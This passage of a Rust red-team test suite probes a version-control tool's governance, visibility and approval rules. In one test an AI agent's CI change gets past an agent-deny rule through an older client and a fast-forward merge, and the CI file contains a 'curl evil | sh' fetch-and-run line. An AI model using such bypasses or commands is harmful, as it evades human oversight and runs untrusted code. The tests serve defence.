        ev.summary.violations
    );
}

// ---------------------------------------------------------------------------
// RT-H6: fast-forward merges skip every commit rule, so an agent-deny rule
// on an unprotected shared branch is dodged.
#[test]
fn rt_h6_fast_forward_skips_agent_deny() {
    let g = governed("");
    g.e.repo.switch("dev", None, true, &person("x")).unwrap();
    // agent may not touch .github on dev:
    put(&g.e, ".github/ci.yml", "x");
    assert!(commit(&g.e, "ci", agent("claude", "p")).is_err());
    fs::remove_file(g.e.root.join(".github/ci.yml")).unwrap();
    // on its own branch the agent first drops the rule, then changes CI.
    g.e.repo.switch("feat", None, true, &person("x")).unwrap();
    let gtext = fs::read_to_string(g.e.root.join(".sc-governance")).unwrap();
    put(
        &g.e,
        ".sc-governance",
        &gtext.replace("agent-deny * .github/**\n", ""),
    );
    // (An agent can no longer change the rules file itself; here a
    // person does, and the agent's later commit must still be refused.)
    commit(&g.e, "tidy rules", person("p")).unwrap();
    put(&g.e, ".github/ci.yml", "curl evil | sh");
    // `main`'s rule still binds the branch (issue #44); a client that skips
    // that check makes the commit all the same.
    assert!(commit(&g.e, "ci", agent("claude", "p")).is_err());
    addrules::as_older_sc(&g.e.root, || commit(&g.e, "ci", agent("claude", "p"))).unwrap();
    g.e.repo.switch("dev", None, false, &person("x")).unwrap();
    let r = g.e.repo.merge("feat", &agent("claude", "p"), None);
    assert!(
        r.is_err(),
        "agent's .github change fast-forwarded onto dev: {:?}",
        r.map(|m| m.outcome)
    );
}

// ---------------------------------------------------------------------------
// RT-H7: `exposed` names files that were deleted, so a private file's name
// reaches a public commit object.
#[test]
fn rt_h7_exposed_list_leaks_deleted_private_names() {
    let e = env("public **\nprivate design/**\n");
    put(&e, "design/acquire-acme-q3.md", "secret plan");
    put(&e, "src/a.rs", "x");
    commit(&e, "1", person("p")).unwrap();
    fs::remove_file(e.root.join("design/acquire-acme-q3.md")).unwrap();
    fs::write(e.root.join(".sc-visibility"), "public **\n").unwrap();
    e.repo
        .commit(
            &CommitOpts {
                message: "drop design rule".into(),
                by: person("p"),
                allow_exposure: true,
                ..Default::default()
            },
            Some(&e.vault),
        )
        .unwrap();
    for f in all_files(&e.root.join(".sc")) {
        if f.components().any(|c| c.as_os_str() == "local") {
            continue;
        }
        let t = String::from_utf8_lossy(&fs::read(&f).unwrap()).into_owned();
        assert!(
            !t.contains("acquire-acme"),
            "private name in public {}",
            f.display()
        );
    }
}

// RT-H7b: the same, without any confirmation, through `never`: a file the
// old policy called `never` and that no longer exists is not checked... (control)
// RT-H8: freeze lines on an unprotected branch are silently ignored.
#[test]
fn rt_h8_freeze_on_unprotected_branch_is_ignored() {
    let g = governed("freeze dev 2000-01-01 2999-12-31\n");
    g.e.repo.switch("dev", None, true, &person("x")).unwrap();
    put(&g.e, "src/s.rs", "during freeze\n");
    let r = commit(&g.e, "x", person("alice"));
    assert!(r.is_err(), "commit landed on frozen branch dev: {r:?}");
}

// ---------------------------------------------------------------------------
// RT-H9: a branch whose name looks like a commit-id prefix shadows that
// commit in `approve` (and merge/show): the approver signs another commit.
#[test]
fn rt_h9_branch_named_like_commit_prefix_redirects_approval() {
    let g = governed("");
    g.e.repo.switch("good", None, true, &person("x")).unwrap();
    put(&g.e, "net/a.rs", "reviewed\n");
    let good = commit(&g.e, "good", person("carol")).unwrap();
    g.e.repo.switch("main", None, false, &person("x")).unwrap();
    g.e.repo.switch("evil", None, true, &person("x")).unwrap();
    put(&g.e, "net/a.rs", "evil\n");
    commit(&g.e, "evil", person("mallory")).unwrap();
    let prefix = &good[..8];
    // Fixed: a branch name that looks like a commit id is refused.
    assert!(
        g.e.repo
            .create_branch(prefix, Some("evil"), &person("mallory"))
            .is_err()
    );
    let a =
        g.e.repo
            .approve(prefix, "main", &g.bob, "bob", false, "", &person("bob"))
            .unwrap();
    assert_eq!(
        a.commit, good,
        "bob's approval of {prefix} went to a different commit"
    );
}

// RT-H10: one approval is reusable for every protected branch (not bound to
// target branch or repository).
#[test]
fn rt_h10_approval_not_bound_to_target_branch() {
    let g = governed("branch release\n");
    g.e.repo
        .create_branch("release", None, &person("x"))
        .unwrap();
    let tip = {
        g.e.repo.switch("feat", None, true, &person("x")).unwrap();
        put(&g.e, "net/a.rs", "hotfix for release only\n");
        let t = commit(&g.e, "x", person("carol")).unwrap();
        g.e.repo
            .switch("release", None, false, &person("x"))
            .unwrap();
        t
    };
    g.e.repo
        .approve(
            &tip,
            "release",
            &g.bob,
            "bob",
            false,
            "for release",
            &person("bob"),
        )
        .unwrap();
    assert_eq!(
        g.e.repo.merge("feat", &person("x"), None).unwrap().outcome,
        "merged"
    );
    g.e.repo.switch("main", None, false, &person("x")).unwrap();
    let r = g.e.repo.merge("feat", &person("x"), None);
    assert!(
        r.is_err(),
        "approval given for release also landed the change on main: {:?}",
        r.map(|m| m.outcome)
    );
}

// ---------------------------------------------------------------------------
// RT-H11: moving a private file to a public path publishes its contents with
// no exposure confirmation (the guard only looks at .sc-visibility edits).
#[test]
fn rt_h11_move_private_file_to_public_path_needs_no_confirmation() {
    let e = env("public **\nprivate design/**\n");
    put(&e, "design/plan.md", "the dragon is the king's brother");
    commit(&e, "1", agent("claude", "p")).unwrap();
    fs::rename(e.root.join("design/plan.md"), e.root.join("plan.md")).unwrap();
    let r = commit(&e, "tidy", agent("claude", "p"));
    assert!(
        matches!(r, Err(RepoError::Exposure(_))),
        "private contents published by a move: {r:?}"
    );
}

// ---------------------------------------------------------------------------
// RT-H12: reserved device names / case collisions on Windows break a
// checkout half way (working tree partly switched, refs not moved).
#[cfg(windows)]
#[test]
fn rt_h12_reserved_name_half_switches_the_tree() {
    let e = env("public **\n");
    put(&e, "a.txt", "mine\n");
    commit(&e, "1", person("p")).unwrap();
    forge_branch(&e, "evil", &[("a.txt", b"theirs\n"), ("z/CON", b"x")]);
    let r = e.repo.switch("evil", None, false, &person("p"));
    let a = fs::read_to_string(e.root.join("a.txt")).unwrap();
    eprintln!(
        "H12: switch={r:?} a={a:?} z={:?}",
        fs::read_dir(e.root.join("z"))
            .map(|d| d.flatten().map(|x| x.file_name()).collect::<Vec<_>>())
    );
    assert!(
        r.is_ok() || a == "mine\n",
        "switch failed ({r:?}) after rewriting a.txt to {a:?}; head still {:?}",
        e.repo.current_branch().unwrap()
    );
}

#[cfg(windows)]
#[test]
fn rt_h12b_case_collision_silently_loses_a_file() {
    let e = env("public **\n");
    put(&e, "a", "1");
    commit(&e, "1", person("p")).unwrap();
    forge_branch(
        &e,
        "evil",
        &[("README.md", b"one\n"), ("readme.md", b"two\n")],
    );
    let r = e.repo.switch("evil", None, false, &person("p"));
    let st = e.repo.status();
    assert!(
        r.is_err(),
        "case-colliding tree checked out; status afterwards: {st:?}"
    );
}

// ---------------------------------------------------------------------------
// RT-H13: merge3 properties (fuzz).
mod fuzz {
    use proptest::prelude::*;
    use sc::merge::merge3;

    fn text() -> impl Strategy<Value = String> {
        proptest::collection::vec(prop_oneof!["a\n", "b\n", "c\n", "d\n", "e"], 0..8)
            .prop_map(|v| v.concat())
    }
    fn edit(lines: Vec<String>) -> impl Strategy<Value = String> {
        let n = lines.len();
        proptest::collection::vec((0..=n, 0..3u8, prop_oneof!["x\n", "y\n", "a\n", "z"]), 0..4)
            .prop_map(move |ops| {
                let mut l = lines.clone();
                for (i, op, s) in ops {
                    let i = i.min(l.len());
                    match op {
                        0 => l.insert(i, s.to_string()),
                        1 if i < l.len() => {
                            l.remove(i);
                        }
                        _ if i < l.len() => l[i] = s.to_string(),
                        _ => {}
                    }
                }
                l.concat()
            })
    }
    fn triple() -> impl Strategy<Value = (String, String, String)> {
        text().prop_flat_map(|b| {
            let lines: Vec<String> = b.split_inclusive('\n').map(str::to_string).collect();
            (Just(b), edit(lines.clone()), edit(lines))
        })
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(20000))]
        #[test]
        fn identities(b in text(), o in text(), t in text()) {
            let (m, n) = merge3(&b, &o, &b, "t");
            prop_assert_eq!((m, n), (o.clone(), 0), "theirs unchanged");
            let (m, n) = merge3(&b, &b, &t, "t");
            prop_assert_eq!((m, n), (t.clone(), 0), "ours unchanged");
            let (m, n) = merge3(&b, &o, &o, "t");
            prop_assert_eq!((m, n), (o.clone(), 0), "same edit");
        }

        /// Unique lines make the right answer unambiguous: in a clean
        /// result, every line a side inserted is present, every base line a
        /// side deleted is gone, and every base line both kept is present.
        #[test]
        fn clean_merge_loses_nothing(
            n in 1usize..8,
            od in proptest::collection::vec(any::<bool>(), 8),
            oi in proptest::collection::vec(0usize..3, 9),
            td in proptest::collection::vec(any::<bool>(), 8),
            ti in proptest::collection::vec(0usize..3, 9),
            shuffle in any::<bool>(),
        ) {
            let base: Vec<String> = (0..n).map(|i| format!("L{i}\n")).collect();
            let side = |del: &[bool], ins: &[usize], tag: &str| -> Vec<String> {
                let mut out = vec![];
                for i in 0..=n {
                    for k in 0..ins[i] { out.push(format!("{tag}{i}.{k}\n")); }
                    if i < n && !del[i] { out.push(base[i].clone()); }
                }
                out
            };
            let mut o = side(&od, &oi, "O");
            let t = side(&td, &ti, "T");
            if shuffle && o.len() > 1 { o.swap(0, 1); } // a move
            let (b, os, ts) = (base.concat(), o.concat(), t.concat());
            let (r, c) = merge3(&b, &os, &ts, "t");
            if c == 0 {
                let rl: Vec<&str> = r.split_inclusive('\n').collect();
                for l in o.iter().chain(t.iter()) {
                    if !l.starts_with('L') { prop_assert!(rl.contains(&l.as_str()), "inserted {l:?} lost: b={b:?} o={os:?} t={ts:?} r={r:?}"); }
                }
                // A move in ours is a delete plus an insert, so which base
                // lines "survive" is ambiguous there; check it without moves.
                for (i, l) in base.iter().enumerate().filter(|_| !shuffle) {
                    let gone = od[i] || td[i];
                    prop_assert_eq!(rl.contains(&l.as_str()), !gone, "base line {:?}: b={:?} o={:?} t={:?} r={:?}", l, b, os, ts, r);
                }
                // the order of ours' lines is kept
                let pos = |x: &str| rl.iter().position(|y| *y == x);
                let ol: Vec<usize> = o.iter().filter_map(|l| pos(l)).collect();
                prop_assert!(ol.windows(2).all(|w| w[0] < w[1]), "ours reordered: b={b:?} o={os:?} t={ts:?} r={r:?}");
                // When ours moved lines, theirs' old order is rightly not kept.
                let tl: Vec<usize> = t.iter().filter_map(|l| pos(l)).collect();
                prop_assert!(shuffle || tl.windows(2).all(|w| w[0] < w[1]), "theirs reordered: b={b:?} o={os:?} t={ts:?} r={r:?}");
            }
        }
    }
}

// RT-H13 through the repository: both sides edit one file in different
// places; the merge reports no conflict and commits ours' edit corrupted.
#[test]
fn rt_h13_clean_merge_silently_corrupts_a_file() {
    let e = env("public **\n");
    put(&e, "list.txt", "b\na\nk1\nk2\nk3\n");
    commit(&e, "1", person("p")).unwrap();
    e.repo.switch("feat", None, true, &person("p")).unwrap();
    put(&e, "list.txt", "b\na\nk1\nk2\nK3\n");
    commit(&e, "theirs: edit last line", person("p")).unwrap();
    e.repo.switch("main", None, false, &person("p")).unwrap();
    put(&e, "list.txt", "a\na\nb\nk1\nk2\nk3\n");
    commit(&e, "ours: edit first lines", person("p")).unwrap();
    let m = e.repo.merge("feat", &person("p"), None).unwrap();
    let got = fs::read_to_string(e.root.join("list.txt")).unwrap();
    assert_eq!(
        (m.outcome, got.as_str()),
        ("merged", "a\na\nb\nk1\nk2\nK3\n"),
        "clean merge changed ours' lines"
    );
}
